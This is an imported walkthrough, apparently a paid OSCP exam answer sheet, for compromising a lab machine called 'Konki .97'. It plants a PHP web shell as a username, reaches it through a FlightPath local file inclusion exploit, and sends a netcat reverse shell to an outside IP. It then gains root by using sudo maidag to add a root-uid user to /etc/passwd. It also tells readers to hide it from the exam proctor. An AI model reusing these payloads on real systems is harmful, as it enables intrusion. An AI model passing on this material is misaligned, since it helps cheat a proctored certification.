# Konki .97 WalkThrough

> Imported from `/tmp/opencode/htb_archives/oscp/OSCP Writeups/Archive/Konki .97 WalkThrough.pdf`
> Category: `misc`

## Page 1

Konki .97 WalkThrough
      MILLHOUSE 80 Web App
      FlightPath 7080 Web App
      Priv Escal




Konki .97 WalkThrough
!!! Make sure You are reading beyound proctor's sight !!!


MILLHOUSE 80 Web App
First register an user in MILLHOUSE web app

it's username must be this


  1     <?php system($_POST["cmd"]);?>


Record your Session ID , let's mark it as my session


FlightPath 7080 Web App
use this exploit to LFI(Local File Inclusion):https://www.exploit-db.com/exploits/47121

don't forget to login once and record REQUEST by burp suite, base on login request and modified
it to continue

and now,use LFI to include below PATH


  1     /var/lib/php/sessions/sess_<my session>


such as


  1     /var/lib/php/sessions/sess_qqqqqqqqqqqqqqqqqqqqqqqqqqq


And write command you want to execute such as reverse shell in POST variability ,such as
below(better to use your own revershell payload)


  1     &cmd=nc 8.8.8.8 4444 -e /bin/bash


Now we have shell,and we can find local.txt in /var/www


Priv Escal
Execute sudo -l

## Page 2

you can find you can execute /usr/sbin/maidag with sudo

By Google, you could find this exploit: https://cxsecurity.com/issue/WLB-2019110141

by this exploit, you can write content to any file with root identity

I recommend you add a new user who's id is same as root, and put it to /etc/passwd

After add it, you can login to new root user by using su

Now, you can get root.txt



Thank you for purchasing, and hope you can pass the exam and become an OSCP!
